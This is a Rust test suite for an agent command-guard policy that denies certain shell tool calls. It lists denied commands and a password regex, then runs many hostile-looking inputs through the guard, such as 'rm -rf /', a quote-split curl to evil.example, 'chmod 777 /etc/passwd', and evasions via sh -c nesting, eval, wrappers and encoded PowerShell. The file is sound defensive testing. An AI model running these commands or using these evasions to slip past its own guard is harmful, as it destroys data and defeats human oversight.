use agent_guard_core::{
    ActorContext, FixedClock, PolicyContext, PolicyRule, RequestId, RuleVerdict, ToolRequest,
};
use agent_guard_policies::{ArgMatcherConfig, ArgMatcherRule};
use serde_json::json;

fn shell_rule() -> Result<ArgMatcherRule, Box<dyn std::error::Error>> {
    let mut cfg = ArgMatcherConfig::new("arg-guard");
    cfg.tool_patterns = vec!["shell::*".to_owned(), "bash".to_owned()];
    cfg.inspect_shell_fields.insert("cmd".to_owned());
    cfg.denied_commands.insert("rm".to_owned());
    cfg.denied_commands.insert("curl".to_owned());
    cfg.denied_commands.insert("chmod".to_owned());
    cfg.deny_regex_patterns = vec![r"(?i)password\s*=".to_owned(), r"rm\s+-rf".to_owned()];
    cfg.max_json_depth = 8;
    Ok(ArgMatcherRule::from_config(cfg)?)
}

fn make_req(tool: &str, args: serde_json::Value) -> ToolRequest {
    ToolRequest::new(
        RequestId::new("req-arg"),
        tool,
        args,
        ActorContext::new("agent"),
    )
}

#[test]
fn arg_matcher_positive_allows_safe_commands_and_unrelated_tools()
-> Result<(), Box<dyn std::error::Error>> {
    let clock = FixedClock::new(1_000);
    let ctx = PolicyContext::new("dev");
    let rule = shell_rule()?;

    let safe = make_req("bash", json!({"cmd": "ls -la /workspace"}));
    assert!(matches!(
        rule.evaluate(&safe, &ctx, &clock)?,
        RuleVerdict::Abstain
    ));

    let unrelated = make_req("read_file", json!({"cmd": "rm -rf /"}));
    assert!(matches!(
        rule.evaluate(&unrelated, &ctx, &clock)?,
        RuleVerdict::Abstain
    ));
    Ok(())
}

#[test]
fn arg_matcher_negative_blocks_denied_commands_and_regex() -> Result<(), Box<dyn std::error::Error>>
{
    let clock = FixedClock::new(1_000);
    let ctx = PolicyContext::new("dev");
    let rule = shell_rule()?;

    let direct_rm = make_req("bash", json!({"cmd": "rm -rf /tmp/data"}));
    assert!(matches!(
        rule.evaluate(&direct_rm, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    let secret_leak = make_req("bash", json!({"cmd": "echo password=supersecret"}));
    assert!(matches!(
        rule.evaluate(&secret_leak, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));
    Ok(())
}

#[test]
fn arg_matcher_evasion_shlex_quotes_wrappers_metachars_and_deep_json()
-> Result<(), Box<dyn std::error::Error>> {
    let clock = FixedClock::new(1_000);
    let ctx = PolicyContext::new("dev");
    let rule = shell_rule()?;

    // Quote-splitting evasion: `r"m" -rf /`
    let quoted_rm = make_req("bash", json!({"cmd": r#"r"m" -rf /"#}));
    assert!(matches!(
        rule.evaluate(&quoted_rm, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    // Single-quote splitting evasion: `c'u'rl https://evil.example`
    let quoted_curl = make_req("bash", json!({"cmd": "c'u'rl https://evil.example"}));
    assert!(matches!(
        rule.evaluate(&quoted_curl, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    // Absolute path & wrapper command evasion: `env -i /bin/rm -rf /`
    let wrapped_rm = make_req("bash", json!({"cmd": "env -i /bin/rm -rf /"}));
    assert!(matches!(
        rule.evaluate(&wrapped_rm, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    // Leading env assignment: `FOO=1 sudo chmod 777 /etc/passwd`
    let env_sudo = make_req("bash", json!({"cmd": "FOO=1 sudo chmod 777 /etc/passwd"}));
    assert!(matches!(
        rule.evaluate(&env_sudo, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    // Shell metacharacters: chaining, subshell, comments
    for payload in [
        "ls; rm -rf /",
        "ls && whoami",
        "ls | sh",
        "echo $(id)",
        "echo `id`",
        "ls # comment",
        "ls\nrm -rf /",
    ] {
        let req = make_req("bash", json!({"cmd": payload}));
        assert!(
            matches!(rule.evaluate(&req, &ctx, &clock)?, RuleVerdict::Deny { .. }),
            "expected deny for metachar payload `{payload}`"
        );
    }

    // Malformed / unclosed quotes must fail closed.
    let unclosed = make_req("bash", json!({"cmd": "echo \"unclosed"}));
    assert!(matches!(
        rule.evaluate(&unclosed, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    // NUL byte in argument must fail closed.
    let nul_arg = make_req("bash", json!({"cmd": "ls\0-la"}));
    assert!(matches!(
        rule.evaluate(&nul_arg, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    // Deeply nested JSON exceeding max_json_depth (8) must fail closed.
    let mut nested = json!("ls");
    for _ in 0..12 {
        nested = json!({"nested": nested});
    }
    let deep_req = make_req("bash", nested);
    assert!(matches!(
        rule.evaluate(&deep_req, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    // Subshells, variable/glob expansions, and wrapper flags with arguments must be denied.
    for evasion in [
        "(rm /workspace/a)",
        "r${x}m /workspace/a",
        "/bin/r? /workspace/a",
        "sudo -u root rm /workspace/a",
        "env -u PATH rm /workspace/a",
    ] {
        let req = make_req("bash", json!({"cmd": evasion}));
        assert!(
            matches!(rule.evaluate(&req, &ctx, &clock)?, RuleVerdict::Deny { .. }),
            "expected deny for evasion payload `{evasion}`"
        );
    }

    // Even when metacharacters are allowed, command chaining must still inspect every segment.
    let mut permissive_cfg = ArgMatcherConfig::new("arg-permissive");
    permissive_cfg.tool_patterns = vec!["bash".to_owned()];
    permissive_cfg.inspect_shell_fields.insert("cmd".to_owned());
    permissive_cfg.denied_commands.insert("rm".to_owned());
    permissive_cfg.block_shell_metacharacters = false;
    let permissive_rule = ArgMatcherRule::from_config(permissive_cfg)?;
    let chained = make_req("bash", json!({"cmd": "ls; rm /tmp/x"}));
    assert!(matches!(
        permissive_rule.evaluate(&chained, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));
    let backtick_chained = make_req("bash", json!({"cmd": "echo `rm /tmp/x`"}));
    assert!(matches!(
        permissive_rule.evaluate(&backtick_chained, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    Ok(())
}

#[test]
fn arg_matcher_shell_interpreters_wrappers_and_nesting_depth()
-> Result<(), Box<dyn std::error::Error>> {
    let clock = FixedClock::new(1_000);
    let ctx = PolicyContext::new("dev");
    let rule = shell_rule()?;

    // Positive: safe nested command inside `sh -c`, safe interpreter script path, safe `eval`,
    // and safe inner argument whose basename happens to match a denied command.
    for allowed in [
        "sh -c 'ls -la /workspace'",
        "sh -c 'ls -la /workspace/rm'",
        "bash /workspace/safe_script.sh",
        "eval \"ls -la /workspace\"",
        "pwsh -NonInteractive -Command 'ls -la /workspace'",
        "sudo -u root ls /workspace/rm",
        "find /workspace -exec ls /workspace +",
    ] {
        let req = make_req("bash", json!({"cmd": allowed}));
        assert!(
            matches!(rule.evaluate(&req, &ctx, &clock)?, RuleVerdict::Abstain),
            "expected safe command `{allowed}` to pass"
        );
    }

    // Negative / evasion: shell interpreters, command flags, script args, new wrappers, eval, and
    // nested shells.
    for denied in [
        "sh -c 'curl https://evil'",
        "bash -lc 'rm /workspace/a'",
        "sh -ec 'rm /workspace/a'",
        "sh -xc 'curl https://evil'",
        "sh --command 'rm /workspace/a'",
        "sh -c -- 'rm /workspace/a'",
        "cmd /c 'rm /workspace/a'",
        "pwsh -Command 'rm /workspace/a'",
        "pwsh -NonInteractive -Command 'rm /workspace/a'",
        "bash /bin/rm",
        "sh -c \"sh -c 'rm /workspace/a'\"",
        "busybox rm /workspace/a",
        "busybox sh -c 'rm /workspace/a'",
        "setsid curl https://evil",
        "stdbuf -o L rm /workspace/a",
        "ionice -c 3 curl https://evil",
        "chrt -f 1 rm /workspace/a",
        "taskset -c 0 rm /workspace/a",
        "doas rm /workspace/a",
        "runuser -u nobody rm /workspace/a",
        "watch rm /workspace/a",
        "strace rm /workspace/a",
        "ltrace curl https://evil",
        "eval \"rm /workspace/a\"",
        "sh -c",
        "/usr/bin/sh -c 'rm /workspace/a'",
        "FOO=1 /bin/bash -Cc 'rm /workspace/a'",
        "sh -c\"rm /workspace/a\"",
        "sh -lc\"curl https://evil\"",
        "env -S \"rm /workspace/a\"",
        "env -iS \"rm /workspace/a\"",
        "env --split-string=\"curl https://evil\"",
        "su root -c \"curl https://evil\"",
        "runuser -u nobody -c \"rm /workspace/a\"",
        "find /workspace -exec rm /workspace +",
        "find /workspace -exec rm {} +",
        "find /workspace -execdir curl https://evil {} ;",
        "pwsh -EncodedCommand cwBoAA==",
        "pwsh -enc cwBoAA==",
        "python3 -c \"import os\"",
        "node -e \"process.exit(1)\"",
        "sh -s",
        "bash.exe -c \"rm /workspace/a\"",
        "timeout 5s sh -c \"rm /workspace/a\"",
    ] {
        let req = make_req("bash", json!({"cmd": denied}));
        assert!(
            matches!(rule.evaluate(&req, &ctx, &clock)?, RuleVerdict::Deny { .. }),
            "expected deny for shell evasion payload `{denied}`"
        );
    }

    // Nesting depth == 4 (MAX_SHELL_NESTING_DEPTH) passes when inner command is safe;
    // nesting depth == 5 (> MAX_SHELL_NESTING_DEPTH) fails closed even for safe commands.
    let depth_4 = make_req(
        "bash",
        json!({"cmd": r#"sh -c "sh -c 'sh -c \"sh -c ls\"'""#}),
    );
    assert!(matches!(
        rule.evaluate(&depth_4, &ctx, &clock)?,
        RuleVerdict::Abstain
    ));

    let depth_5 = make_req(
        "bash",
        json!({"cmd": "sh -c 'eval \"sh -c \\\"eval \\\\\\\"sh -c ls\\\\\\\"\\\"\"'"}),
    );
    assert!(matches!(
        rule.evaluate(&depth_5, &ctx, &clock)?,
        RuleVerdict::Deny { .. }
    ));

    // Invalid regex in `deny_regex_patterns` still reports `PolicyError::InvalidPattern` with the
    // offending pattern.
    let mut bad_cfg = ArgMatcherConfig::new("bad-regex");
    bad_cfg.deny_regex_patterns = vec!["valid.*".to_owned(), "[unclosed".to_owned()];
    let err = ArgMatcherRule::from_config(bad_cfg);
    assert!(matches!(
        err,
        Err(agent_guard_policies::PolicyError::InvalidPattern { ref pattern, .. })
            if pattern == "[unclosed"
    ));

    Ok(())
}
